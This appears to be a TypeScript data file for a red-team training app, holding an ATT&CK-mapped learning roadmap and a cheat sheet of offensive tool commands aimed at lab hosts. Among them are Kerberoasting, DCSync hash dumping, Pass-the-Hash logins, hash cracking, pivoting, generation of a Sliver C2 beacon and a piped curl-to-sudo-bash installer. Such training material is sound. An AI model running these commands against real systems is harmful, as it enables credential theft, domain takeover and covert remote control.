import { RoadmapPhase, ToolCommand } from '../types/redtrace';

export const RED_TEAM_ROADMAP: RoadmapPhase[] = [
  {
    id: 'phase-01-foundations',
    order: 1,
    title: 'Foundations & Debian Operator Craft',
    tacticCode: 'PRE-ATT&CK',
    description:
      'Build fluency in Debian/Ubuntu internals, Bash pipelines, TCP/IP packet behavior, and scripting before touching offensive tooling.',
    topics: [
      {
        id: 'topic-01-linux-shell',
        phaseId: 'phase-01-foundations',
        title: 'Debian Linux Internals & Bash Automation',
        mitreId: 'T1059.004',
        tactic: 'Foundations',
        estimatedHours: 8,
        summary:
          'Master systemd services, file permissions, process trees, piping, tmux multiplexing, and writing clean POSIX/Bash enumeration loops.',
        keyConcepts: ['File descriptors & redirection', 'systemd & cron inspection', 'tmux & SSH multiplexing', 'jq / awk / grep pipelines'],
        labs: [
          {
            id: 'lab-01-tmux-setup',
            label: 'Configure a 3-pane tmux operator workflow with logging enabled',
            debianHint: 'sudo apt install tmux && mkdir -p ~/labs/logs',
          },
          {
            id: 'lab-01-proc-audit',
            label: 'Write a Bash script enumerating listening sockets and SUID binaries',
            debianHint: 'ss -tulnp && find / -perm -4000 2>/dev/null',
          },
          {
            id: 'lab-01-systemd-check',
            label: 'Inspect custom unit files and non-root timers on a local Debian VM',
            debianHint: 'systemctl list-timers --all',
          },
        ],
      },
      {
        id: 'topic-01-networking',
        phaseId: 'phase-01-foundations',
        title: 'TCP/IP, DNS & Packet Analysis',
        mitreId: 'T1040',
        tactic: 'Foundations',
        estimatedHours: 8,
        summary:
          'Understand subnetting, ARP, DNS resolution paths, TLS handshakes, and live packet inspection using tcpdump and Wireshark on Debian.',
        keyConcepts: ['Three-way handshake & flags', 'DNS record types & zone queries', 'tcpdump BPF filters', 'HTTP/2 vs HTTP/1.1 headers'],
        labs: [
          {
            id: 'lab-01-tcpdump',
            label: 'Capture and filter lab HTTP/DNS traffic with tcpdump and inspect in Wireshark',
            debianHint: 'sudo tcpdump -i eth0 -w lab.pcap port 53 or port 80',
          },
          {
            id: 'lab-01-dns-trace',
            label: 'Trace full iterative DNS resolution and inspect SPF/DMARC records',
            debianHint: 'dig +trace example.org && dig TXT _dmarc.example.org',
          },
        ],
      },
      {
        id: 'topic-01-scripting',
        phaseId: 'phase-01-foundations',
        title: 'Python & Go Tooling Foundations',
        mitreId: 'T1059.006',
        tactic: 'Foundations',
        estimatedHours: 10,
        summary:
          'Write lightweight HTTP scanners, custom socket clients, and cross-compiled static Go binaries from your Debian desktop.',
        keyConcepts: ['Python requests & asyncio', 'Virtualenvs & pipx isolation', 'Go cross-compilation (GOOS=linux/windows)', 'JSON/YAML parsing'],
        labs: [
          {
            id: 'lab-01-py-scanner',
            label: 'Build an async Python port banner grabber against your local lab subnet',
            debianHint: 'python3 -m venv .venv && source .venv/bin/activate',
          },
          {
            id: 'lab-01-go-build',
            label: 'Compile a static Go binary on Debian for portable lab execution',
            debianHint: 'CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -ldflags="-s -w"',
          },
        ],
      },
    ],
  },
  {
    id: 'phase-02-recon',
    order: 2,
    title: 'Reconnaissance & Attack Surface Mapping',
    tacticCode: 'TA0043',
    description:
      'Discover external assets, enumerate subdomains, fingerprint services cleanly, and map exposed infrastructure without blind noise.',
    topics: [
      {
        id: 'topic-02-osint',
        phaseId: 'phase-02-recon',
        title: 'Passive OSINT & Subdomain Discovery',
        mitreId: 'T1593 / T1596',
        tactic: 'Reconnaissance',
        estimatedHours: 6,
        summary:
          'Correlate Certificate Transparency logs, ASN ranges, DNS records, and public metadata to chart target scope before sending a single packet.',
        keyConcepts: ['Certificate transparency (crt.sh)', 'ASN & CIDR mapping', 'Passive DNS correlation', 'Git & leak hygiene checks'],
        labs: [
          {
            id: 'lab-02-subfinder',
            label: 'Enumerate subdomains passively and resolve live hosts with httpx',
            debianHint: 'subfinder -d lab.local -silent | httpx -status-code -title',
          },
          {
            id: 'lab-02-asn-map',
            label: 'Query WHOIS/BGP ASN blocks for an authorized bug-bounty scope',
            debianHint: 'whois -h whois.radb.net -- "-i origin AS15169" | grep route',
          },
        ],
      },
      {
        id: 'topic-02-active-scan',
        phaseId: 'phase-02-recon',
        title: 'Active Scanning & Service Fingerprinting',
        mitreId: 'T1595.002',
        tactic: 'Reconnaissance',
        estimatedHours: 7,
        summary:
          'Run disciplined two-stage port discovery and targeted NSE scripting while managing scan timing, rate limits, and output parsing.',
        keyConcepts: ['SYN vs Connect scans', 'Two-stage port discovery', 'Nmap NSE script categories', 'XML/Grepable output parsing'],
        labs: [
          {
            id: 'lab-02-nmap-two-stage',
            label: 'Run fast full-port discovery followed by targeted -sCV enumeration on a HTB/THM host',
            debianHint: 'nmap -p- --min-rate 2000 -T4 -oG ports.gnmap 10.10.10.x',
          },
          {
            id: 'lab-02-smb-banner',
            label: 'Fingerprint SMB, LDAP, and WinRM ports on a lab domain controller',
            debianHint: 'nxc smb 10.10.10.0/24',
          },
        ],
      },
      {
        id: 'topic-02-web-discovery',
        phaseId: 'phase-02-recon',
        title: 'Web Directory, VHost & API Fuzzing',
        mitreId: 'T1595.003',
        tactic: 'Reconnaissance',
        estimatedHours: 7,
        summary:
          'Locate hidden administrative panels, virtual hosts, REST/GraphQL endpoints, and misconfigured storage buckets using wordlists and response calibration.',
        keyConcepts: ['VHost vs path fuzzing', 'ffuf auto-calibration (-ac)', 'API schema discovery', 'Wordlist curation (SecLists)'],
        labs: [
          {
            id: 'lab-02-ffuf-vhost',
            label: 'Discover hidden virtual hosts on a lab Nginx server using ffuf',
            debianHint: 'ffuf -u http://10.10.10.10 -H "Host: FUZZ.lab.local" -w subdomains.txt -ac',
          },
          {
            id: 'lab-02-api-fuzz',
            label: 'Enumerate REST API routes and HTTP verbs with response size filtering',
            debianHint: 'ffuf -u http://10.10.10.10/api/FUZZ -w api-endpoints.txt -mc 200,201,401,403',
          },
        ],
      },
    ],
  },
  {
    id: 'phase-03-initial-access',
    order: 3,
    title: 'Initial Access & Web Exploitation',
    tacticCode: 'TA0001',
    description:
      'Analyze authentication flaws, server-side vulnerabilities, and simulated phishing delivery chains to establish a first foothold.',
    topics: [
      {
        id: 'topic-03-auth-web',
        phaseId: 'phase-03-initial-access',
        title: 'Authentication, JWT & Access Control Flaws',
        mitreId: 'T1190',
        tactic: 'Initial Access',
        estimatedHours: 9,
        summary:
          'Test session cookies, JWT signature/claim handling, IDORs, OAuth redirect logic, and password-reset flows using an intercepting proxy.',
        keyConcepts: ['Burp Suite / mitmproxy interception', 'IDOR & BOLA patterns', 'JWT alg confusion & kid checks', 'CSRF & CORS misconfigurations'],
        labs: [
          {
            id: 'lab-03-jwt-lab',
            label: 'Complete 3 PortSwigger Web Security Academy JWT & Access Control labs',
            debianHint: 'Use Firefox FoxyProxy -> 127.0.0.1:8080',
          },
          {
            id: 'lab-03-idor-audit',
            label: 'Identify and document a horizontal privilege escalation in OWASP Juice Shop',
            debianHint: 'docker run --rm -p 3001:3000 bkimminich/juice-shop',
          },
        ],
      },
      {
        id: 'topic-03-injection-rce',
        phaseId: 'phase-03-initial-access',
        title: 'SQLi, SSRF, SSTI & Deserialization',
        mitreId: 'T1190',
        tactic: 'Initial Access',
        estimatedHours: 11,
        summary:
          'Understand how untrusted input crosses trust boundaries into SQL queries, template engines, internal metadata endpoints, or object deserializers.',
        keyConcepts: ['Union & blind SQL injection', 'SSRF to internal cloud/localhost ports', 'Jinja2 / Twig SSTI', 'Insecure file upload bypasses'],
        labs: [
          {
            id: 'lab-03-ssrf-lab',
            label: 'Pivot through a vulnerable SSRF endpoint to reach an internal admin service',
            debianHint: 'Verify blind SSRF callbacks via local Python http.server',
          },
          {
            id: 'lab-03-ssti-lab',
            label: 'Exploit a Jinja2 template injection in a local Flask lab container',
            debianHint: 'Test benign math probes {{7*7}} before reading env',
          },
        ],
      },
      {
        id: 'topic-03-phishing-ops',
        phaseId: 'phase-03-initial-access',
        title: 'Phishing Infrastructure & Payload Delivery',
        mitreId: 'T1566',
        tactic: 'Initial Access',
        estimatedHours: 6,
        summary:
          'Study SPF/DKIM/DMARC alignment, GoPhish campaign architecture, HTML smuggling mechanics, and Mark-of-the-Web (MotW) considerations.',
        keyConcepts: ['Email authentication (SPF/DKIM/DMARC)', 'GoPhish tracking & landing pages', 'HTML smuggling concepts', 'Container formats (ISO/IMG/ZIP)'],
        labs: [
          {
            id: 'lab-03-gophish-local',
            label: 'Deploy GoPhish in a local Docker lab and run a simulated test email to MailHog',
            debianHint: 'docker compose up gophish mailhog',
          },
          {
            id: 'lab-03-spf-audit',
            label: 'Audit domain DNS records to classify spoofability posture',
            debianHint: 'checkdmarc or dig TXT domain.local',
          },
        ],
      },
    ],
  },
  {
    id: 'phase-04-execution',
    order: 4,
    title: 'Execution & Post-Exploitation Shells',
    tacticCode: 'TA0002',
    description:
      'Stabilize interactive shells, leverage native OS binaries (LOLBAS/GTFOBins), and execute tasks reliably across Linux and Windows.',
    topics: [
      {
        id: 'topic-04-shells-pty',
        phaseId: 'phase-04-execution',
        title: 'Reverse Shells & Interactive PTY Stabilization',
        mitreId: 'T1059.004',
        tactic: 'Execution',
        estimatedHours: 5,
        summary:
          'Handle staged vs stageless listeners, upgrade dumb netcat shells to full TTYs with job control, and transfer tools reliably over HTTP/SMB.',
        keyConcepts: ['Python pty.spawn + stty raw -echo', 'rlwrap listener ergonomics', 'Socat encrypted shells', 'In-memory file staging'],
        labs: [
          {
            id: 'lab-04-tty-upgrade',
            label: 'Upgrade a raw netcat shell on a local VM to full resizeable bash TTY',
            debianHint: 'python3 -c "import pty; pty.spawn(\'/bin/bash\')" && stty raw -echo; fg',
          },
          {
            id: 'lab-04-file-transfer',
            label: 'Transfer scripts between Debian host and target via HTTP, SMB, and base64',
            debianHint: 'python3 -m http.server 8000',
          },
        ],
      },
      {
        id: 'topic-04-lolbins',
        phaseId: 'phase-04-execution',
        title: 'PowerShell, WMI & Living-off-the-Land',
        mitreId: 'T1059.001 / T1047',
        tactic: 'Execution',
        estimatedHours: 8,
        summary:
          'Study PowerShell execution mechanics, WMI/WinRM remote execution from Linux via Impacket/Evil-WinRM, and LOLBAS/GTFOBins catalogs.',
        keyConcepts: ['Evil-WinRM from Debian', 'Impacket wmiexec / smbexec', 'GTFOBins & LOLBAS analysis', 'Execution policy & Constrained Language Mode'],
        labs: [
          {
            id: 'lab-04-evil-winrm',
            label: 'Connect to a Windows lab VM from Debian using Evil-WinRM and upload a diagnostic script',
            debianHint: 'gem install evil-winrm && evil-winrm -i 10.10.10.20 -u labuser -p Pass123!',
          },
          {
            id: 'lab-04-gtfobins',
            label: 'Practice identifying 5 benign-looking Linux binaries with unintended execution paths',
            debianHint: 'Audit sudo -l outputs against GTFOBins criteria',
          },
        ],
      },
    ],
  },
  {
    id: 'phase-05-privesc-lateral',
    order: 5,
    title: 'Privilege Escalation & Lateral Movement',
    tacticCode: 'TA0004 / TA0008',
    description:
      'Escalate local privileges on Linux and Windows hosts, harvest credentials responsibly, and pivot cleanly across segmented subnets.',
    topics: [
      {
        id: 'topic-05-linux-privesc',
        phaseId: 'phase-05-privesc-lateral',
        title: 'Linux Privilege Escalation (SUID, Capabilities, Cron)',
        mitreId: 'T1548.001',
        tactic: 'Privilege Escalation',
        estimatedHours: 9,
        summary:
          'Audit sudoers rules, POSIX capabilities, writable systemd units, PATH hijacking, wildcard tar abuse, and LinPEAS findings methodically.',
        keyConcepts: ['POSIX capabilities (getcap)', 'Sudo LD_PRELOAD & env_keep', 'Writable cron & systemd paths', 'Docker/LXD group escalation'],
        labs: [
          {
            id: 'lab-05-linpeas',
            label: 'Run LinPEAS in a practice Linux VM and verify 3 manual escalation paths without automated scripts',
            debianHint: 'getcap -r / 2>/dev/null',
          },
          {
            id: 'lab-05-sudo-lab',
            label: 'Exploit a misconfigured sudo NOPASSWD rule in a TryHackMe/HTB Linux box',
            debianHint: 'sudo -l',
          },
        ],
      },
      {
        id: 'topic-05-windows-privesc',
        phaseId: 'phase-05-privesc-lateral',
        title: 'Windows Token, Service & Registry PrivEsc',
        mitreId: 'T1134 / T1574',
        tactic: 'Privilege Escalation',
        estimatedHours: 9,
        summary:
          'Analyze Windows service binary permissions, unquoted service paths, AlwaysInstallElevated, and SeImpersonatePrivilege token abuse.',
        keyConcepts: ['Service ACLs & unquoted paths', 'SeImpersonatePrivilege (PrintSpoofer/GodPotato)', 'WinPEAS triage', 'Scheduled task & DLL search order'],
        labs: [
          {
            id: 'lab-05-win-service',
            label: 'Audit Windows service permissions via sc.exe/accesschk and escalate in a practice lab',
            debianHint: 'Cross-reference WinPEAS output manually with icacls',
          },
          {
            id: 'lab-05-token-lab',
            label: 'Understand SeImpersonatePrivilege mechanics on a Windows Server lab target',
            debianHint: 'whoami /priv',
          },
        ],
      },
      {
        id: 'topic-05-pivoting',
        phaseId: 'phase-05-privesc-lateral',
        title: 'Tunneling & Subnet Pivoting (Ligolo-ng / Chisel)',
        mitreId: 'T1090',
        tactic: 'Lateral Movement',
        estimatedHours: 7,
        summary:
          'Route Debian tools through compromised dual-homed hosts using SSH dynamic SOCKS, Chisel, and high-speed TUN interfaces via Ligolo-ng.',
        keyConcepts: ['Ligolo-ng TUN interface routing', 'SSH -D / -L / -R forwarding', 'Proxychains4 DNS caveats', 'Double pivoting across VLANs'],
        labs: [
          {
            id: 'lab-05-ligolo',
            label: 'Set up a Ligolo-ng TUN interface on Debian and scan a simulated internal 172.16.x.x subnet',
            debianHint: 'sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up',
          },
          {
            id: 'lab-05-ssh-socks',
            label: 'Configure SSH dynamic SOCKS5 proxy and run Impacket through proxychains4',
            debianHint: 'ssh -fN -D 1080 user@pivot-host && proxychains4 -q nxc smb 172.16.10.0/24',
          },
        ],
      },
    ],
  },
  {
    id: 'phase-06-active-directory',
    order: 6,
    title: 'Active Directory & Kerberos Operations',
    tacticCode: 'TA0006',
    description:
      'Map AD attack graphs with BloodHound, abuse Kerberos authentication mechanics, and execute controlled domain escalation.',
    topics: [
      {
        id: 'topic-06-bloodhound',
        phaseId: 'phase-06-active-directory',
        title: 'AD Enumeration & BloodHound Attack Paths',
        mitreId: 'T1087.002',
        tactic: 'Discovery',
        estimatedHours: 8,
        summary:
          'Collect domain objects, sessions, and ACL relationships from Debian via bloodhound-python or SharpHound and interpret shortest paths to Domain Admin.',
        keyConcepts: ['LDAP & BloodHound CE', 'GenericAll / WriteDacl / ForceChangePassword', 'Session hunting & local admin reuse', 'ADCS template discovery (Certipy)'],
        labs: [
          {
            id: 'lab-06-bh-python',
            label: 'Run bloodhound-python from Debian against an AD lab and map 2 ACL escalation paths',
            debianHint: 'bloodhound-python -u user -p pass -d lab.local -ns 10.10.10.5 -c All',
          },
          {
            id: 'lab-06-certipy',
            label: 'Enumerate Active Directory Certificate Services templates with Certipy',
            debianHint: 'certipy find -u user@lab.local -p pass -dc-ip 10.10.10.5 -vulnerable',
          },
        ],
      },
      {
        id: 'topic-06-kerberos',
        phaseId: 'phase-06-active-directory',
        title: 'Kerberoasting, AS-REP Roasting & Delegation',
        mitreId: 'T1558.003',
        tactic: 'Credential Access',
        estimatedHours: 10,
        summary:
          'Exploit Kerberos ticket flows including SPN TGS requests, pre-auth disabled accounts, and Unconstrained/Constrained/RBCD delegation.',
        keyConcepts: ['TGT vs TGS lifecycle', 'GetUserSPNs.py & GetNPUsers.py', 'Pass-the-Ticket (KRB5CCNAME)', 'Constrained & Resource-Based Delegation'],
        labs: [
          {
            id: 'lab-06-kerberoast',
            label: 'Request a service TGS ticket with Impacket and audit offline cracking speed',
            debianHint: 'impacket-GetUserSPNs lab.local/user:pass -dc-ip 10.10.10.5 -request',
          },
          {
            id: 'lab-06-rbcd',
            label: 'Practice S4U2Self/S4U2Proxy delegation in a GOAD or HTB Active Directory lab',
            debianHint: 'export KRB5CCNAME=admin.ccache',
          },
        ],
      },
      {
        id: 'topic-06-ntlm-dcsync',
        phaseId: 'phase-06-active-directory',
        title: 'Pass-the-Hash, NTLM Relay & DCSync',
        mitreId: 'T1550.002 / T1003.006',
        tactic: 'Credential Access',
        estimatedHours: 9,
        summary:
          'Execute Pass-the-Hash authentication, relay NTLM challenges to LDAP/SMB without signing, and understand DCSync replication privileges.',
        keyConcepts: ['SMB signing checks', 'ntlmrelayx.py to LDAP/ADCS', 'secretsdump.py & LSA/SAM extraction', 'DCSync (DS-Replication-Get-Changes-All)'],
        labs: [
          {
            id: 'lab-06-relay-check',
            label: 'Identify hosts lacking SMB signing and map relay targets in a local AD lab',
            debianHint: 'nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt',
          },
          {
            id: 'lab-06-secretsdump',
            label: 'Demonstrate DCSync extraction in a controlled Domain Admin lab state',
            debianHint: 'impacket-secretsdump -just-dc-ntlm lab.local/admin@10.10.10.5 -hashes :NTHASH',
          },
        ],
      },
    ],
  },
  {
    id: 'phase-07-evasion-c2',
    order: 7,
    title: 'Defense Evasion, OpSec & C2 Operations',
    tacticCode: 'TA0005 / TA0011',
    description:
      'Design resilient Command & Control redirectors, understand EDR/AMSI/ETW telemetry, and minimize operational noise.',
    topics: [
      {
        id: 'topic-07-c2-arch',
        phaseId: 'phase-07-evasion-c2',
        title: 'C2 Architecture, Redirectors & Listeners (Sliver)',
        mitreId: 'T1071.001 / T1090.003',
        tactic: 'Command and Control',
        estimatedHours: 9,
        summary:
          'Deploy Sliver C2 in a local lab behind Nginx/Caddy HTTPS redirectors, configure mTLS/HTTPS beacons, and manage jitter/sleep profiles.',
        keyConcepts: ['Teamserver isolation & redirectors', 'Beacon sleep & jitter math', 'HTTP C2 profile headers', 'mTLS & DNS C2 trade-offs'],
        labs: [
          {
            id: 'lab-07-sliver-setup',
            label: 'Install Sliver server/client on Debian and generate a local HTTPS lab beacon',
            debianHint: 'curl https://sliver.sh/install | sudo bash (verify script first)',
          },
          {
            id: 'lab-07-nginx-redir',
            label: 'Configure an Nginx reverse proxy redirector filtering by User-Agent/URI path',
            debianHint: 'sudo nginx -t && sudo systemctl reload nginx',
          },
        ],
      },
      {
        id: 'topic-07-telemetry-evasion',
        phaseId: 'phase-07-evasion-c2',
        title: 'EDR Telemetry, AMSI/ETW & OpSec Hygiene',
        mitreId: 'T1562.001',
        tactic: 'Defense Evasion',
        estimatedHours: 10,
        summary:
          'Understand Sysmon event logs, Windows Event IDs (4624/4688/4104), ETW/AMSI inspection hooks, and why noisy commands trigger alerts.',
        keyConcepts: ['Sysmon & Event ID 4104', 'Userland hooking vs direct syscalls', 'In-memory .NET assembly execution', 'Avoiding disk-drop artifacts'],
        labs: [
          {
            id: 'lab-07-sysmon-lab',
            label: 'Deploy Sysmon on a Windows lab VM and observe telemetry generated by your own lab commands',
            debianHint: 'Inspect Event Viewer -> Microsoft-Windows-Sysmon/Operational',
          },
          {
            id: 'lab-07-opsec-review',
            label: 'Audit your Phase 4–6 command habits and replace noisy disk drops with safer workflows',
            debianHint: 'Compare process creation trees before/after OpSec tuning',
          },
        ],
      },
    ],
  },
  {
    id: 'phase-08-exfil-reporting',
    order: 8,
    title: 'Exfiltration, Impact & Operator Reporting',
    tacticCode: 'TA0010',
    description:
      'Complete the engagement lifecycle with controlled proof-of-impact, clean host cleanup, executive reporting, and Purple Team handoffs.',
    topics: [
      {
        id: 'topic-08-exfil-cleanup',
        phaseId: 'phase-08-exfil-reporting',
        title: 'Controlled Exfiltration & Host Cleanup',
        mitreId: 'T1041',
        tactic: 'Exfiltration',
        estimatedHours: 5,
        summary:
          'Validate data egress controls with synthetic canary files, maintain strict artifact logs during labs, and restore hosts cleanly.',
        keyConcepts: ['Synthetic canary proof data', 'Egress filtering & DLP telemetry', 'Artifact tracking ledger', 'Rollback & persistence removal'],
        labs: [
          {
            id: 'lab-08-canary-test',
            label: 'Validate encrypted egress over HTTPS/DNS using non-sensitive synthetic test data',
            debianHint: 'Use sha256sum before/after transfer to verify integrity',
          },
        ],
      },
      {
        id: 'topic-08-reporting',
        phaseId: 'phase-08-exfil-reporting',
        title: 'Attack Narrative & Purple Team Debrief',
        mitreId: 'TA0040',
        tactic: 'Reporting',
        estimatedHours: 7,
        summary:
          'Translate technical kill chains into actionable risk narratives, MITRE ATT&CK heatmaps, Sigma detection rules, and remediation priorities.',
        keyConcepts: ['Executive vs technical finding structure', 'MITRE ATT&CK timeline mapping', 'Sigma / KQL detection recommendations', 'CVSS vs business-impact framing'],
        labs: [
          {
            id: 'lab-08-full-report',
            label: 'Write a full end-to-end Red Team engagement report for your most recent multi-host AD lab',
            debianHint: 'Include timestamped IOCs and defensive Sigma rule ideas',
          },
        ],
      },
    ],
  },
];

export const TOOL_COMMANDS: ToolCommand[] = [
  {
    id: 'cmd-nmap-twostage',
    tool: 'Nmap',
    phaseId: 'phase-02-recon',
    phaseLabel: 'Reconnaissance',
    mitreId: 'T1595.002',
    title: 'Two-Stage TCP Discovery & Version Probe',
    command: 'nmap -p- --min-rate 2000 -T4 -oG ports.gnmap 10.10.10.10 && nmap -sCV -p$(grep -oP "\\d+(?=/open)" ports.gnmap | paste -sd,) -oA detailed_scan 10.10.10.10',
    debianInstall: 'sudo apt install nmap',
    notes: 'Splits noisy full-port discovery from targeted NSE script scanning and saves all 3 formats (-oA).',
    opsecLevel: 'Loud',
  },
  {
    id: 'cmd-subfinder-httpx',
    tool: 'Subfinder + httpx',
    phaseId: 'phase-02-recon',
    phaseLabel: 'Reconnaissance',
    mitreId: 'T1596',
    title: 'Passive Subdomain Probe & Tech Fingerprinting',
    command: 'subfinder -d lab.local -silent | httpx -silent -status-code -title -tech-detect -o live_hosts.txt',
    debianInstall: 'go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest',
    notes: 'Maps live HTTP/HTTPS virtual hosts cleanly before deeper content discovery.',
    opsecLevel: 'Moderate',
  },
  {
    id: 'cmd-ffuf-vhost',
    tool: 'ffuf',
    phaseId: 'phase-02-recon',
    phaseLabel: 'Reconnaissance',
    mitreId: 'T1595.003',
    title: 'Auto-Calibrated Virtual Host Enumeration',
    command: 'ffuf -u http://10.10.10.10 -H "Host: FUZZ.lab.local" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -ac',
    debianInstall: 'sudo apt install ffuf seclists',
    notes: 'The -ac flag auto-calibrates baseline 404/default responses so wildcard vhosts do not flood results.',
    opsecLevel: 'Loud',
  },
  {
    id: 'cmd-nxc-smb',
    tool: 'NetExec (nxc)',
    phaseId: 'phase-02-recon',
    phaseLabel: 'Reconnaissance',
    mitreId: 'T1135',
    title: 'SMB Signing & Domain Enumeration Sweep',
    command: 'nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt',
    debianInstall: 'pipx install git+https://github.com/Pennyw0rth/NetExec',
    notes: 'Identifies domain controllers, OS builds, and hosts with SMB signing disabled in a single sweep.',
    opsecLevel: 'Moderate',
  },
  {
    id: 'cmd-python-pty',
    tool: 'Python3 / stty',
    phaseId: 'phase-04-execution',
    phaseLabel: 'Execution',
    mitreId: 'T1059.004',
    title: 'Linux Interactive PTY Shell Upgrade',
    command: "python3 -c 'import pty; pty.spawn(\"/bin/bash\")' # then Ctrl+Z -> stty raw -echo; fg -> export TERM=xterm-256color",
    debianInstall: 'Pre-installed on Debian/Ubuntu',
    notes: 'Restores tab completion, arrow keys, and Ctrl+C signal handling inside a raw reverse shell.',
    opsecLevel: 'Low Noise',
  },
  {
    id: 'cmd-evil-winrm',
    tool: 'Evil-WinRM',
    phaseId: 'phase-04-execution',
    phaseLabel: 'Execution',
    mitreId: 'T1021.006',
    title: 'WinRM Interactive Operator Session (Pass or Hash)',
    command: 'evil-winrm -i 10.10.10.20 -u svc_ops -H <NTHASH>',
    debianInstall: 'sudo gem install evil-winrm',
    notes: 'Supports Pass-the-Hash (-H), Kerberos (-r), and built-in upload/download helpers from Debian.',
    opsecLevel: 'Moderate',
  },
  {
    id: 'cmd-linpeas-audit',
    tool: 'Linux Native Audit',
    phaseId: 'phase-05-privesc-lateral',
    phaseLabel: 'PrivEsc & Lateral',
    mitreId: 'T1548.001',
    title: 'Manual SUID, Capabilities & Sudo Triage',
    command: 'sudo -l; getcap -r / 2>/dev/null; find / -perm -4000 -type f 2>/dev/null',
    debianInstall: 'Built-in coreutils / libcap2-bin',
    notes: 'Fast manual PrivEsc triage on Linux without dropping external enumeration scripts to disk.',
    opsecLevel: 'Low Noise',
  },
  {
    id: 'cmd-ligolo-setup',
    tool: 'Ligolo-ng',
    phaseId: 'phase-05-privesc-lateral',
    phaseLabel: 'PrivEsc & Lateral',
    mitreId: 'T1090',
    title: 'Create Debian TUN Interface & Start Proxy',
    command: 'sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up && ./proxy -selfcert -laddr 0.0.0.0:11601',
    debianInstall: 'Download release binary from nicocha30/ligolo-ng',
    notes: 'Avoids proxychains quirks by giving your Debian workstation native Layer-3 routing into pivot subnets.',
    opsecLevel: 'Low Noise',
  },
  {
    id: 'cmd-bloodhound-py',
    tool: 'BloodHound.py',
    phaseId: 'phase-06-active-directory',
    phaseLabel: 'Active Directory',
    mitreId: 'T1087.002',
    title: 'Remote AD Graph Collection from Debian',
    command: 'bloodhound-python -u jdoe -p "Password123!" -d lab.local -ns 10.10.10.5 -c All --zip',
    debianInstall: 'pipx install bloodhound',
    notes: 'Collects users, groups, GPOs, ACLs, and sessions straight from Linux without running SharpHound on disk.',
    opsecLevel: 'Loud',
  },
  {
    id: 'cmd-impacket-spn',
    tool: 'Impacket GetUserSPNs',
    phaseId: 'phase-06-active-directory',
    phaseLabel: 'Active Directory',
    mitreId: 'T1558.003',
    title: 'Kerberoasting Service Tickets (TGS)',
    command: 'impacket-GetUserSPNs lab.local/jdoe:"Password123!" -dc-ip 10.10.10.5 -request -outputfile tgs_hashes.txt',
    debianInstall: 'pipx install impacket',
    notes: 'Requests TGS tickets for SPN-registered accounts. Watch for Event ID 4769 RC4 (0x17) detections.',
    opsecLevel: 'Moderate',
  },
  {
    id: 'cmd-impacket-secrets',
    tool: 'Impacket SecretsDump',
    phaseId: 'phase-06-active-directory',
    phaseLabel: 'Active Directory',
    mitreId: 'T1003.006',
    title: 'Targeted DCSync User Hash Extraction',
    command: 'impacket-secretsdump -just-dc-user krbtgt lab.local/admin@10.10.10.5 -hashes :NTHASH',
    debianInstall: 'pipx install impacket',
    notes: 'Using -just-dc-user retrieves a single account rather than dumping the entire NTDS.dit noisily.',
    opsecLevel: 'Moderate',
  },
  {
    id: 'cmd-certipy-find',
    tool: 'Certipy',
    phaseId: 'phase-06-active-directory',
    phaseLabel: 'Active Directory',
    mitreId: 'T1649',
    title: 'ADCS Vulnerable Certificate Template Audit',
    command: 'certipy find -u jdoe@lab.local -p "Password123!" -dc-ip 10.10.10.5 -vulnerable -stdout',
    debianInstall: 'pipx install certipy-ad',
    notes: 'Detects ESC1–ESC13 misconfigurations across enterprise Certificate Authorities.',
    opsecLevel: 'Low Noise',
  },
  {
    id: 'cmd-hashcat-kerb',
    tool: 'Hashcat',
    phaseId: 'phase-06-active-directory',
    phaseLabel: 'Active Directory',
    mitreId: 'T1110.002',
    title: 'Offline Kerberos 5 TGS-REP Audit (Mode 13100)',
    command: 'hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule',
    debianInstall: 'sudo apt install hashcat',
    notes: 'Audits Kerberoasted TGS hashes offline on your GPU/CPU host without touching the domain controller.',
    opsecLevel: 'Low Noise',
  },
  {
    id: 'cmd-sliver-beacon',
    tool: 'Sliver C2',
    phaseId: 'phase-07-evasion-c2',
    phaseLabel: 'Evasion & C2',
    mitreId: 'T1071.001',
    title: 'Generate Lab HTTPS Beacon in Sliver Console',
    command: 'generate beacon --http https://c2.lab.local --os windows --arch amd64 --seconds 30 --jitter 25 --save ./implants/',
    debianInstall: 'curl https://sliver.sh/install | sudo bash',
    notes: 'Always configure realistic sleep and jitter intervals in lab emulations to model realistic C2 traffic.',
    opsecLevel: 'Low Noise',
  },
];
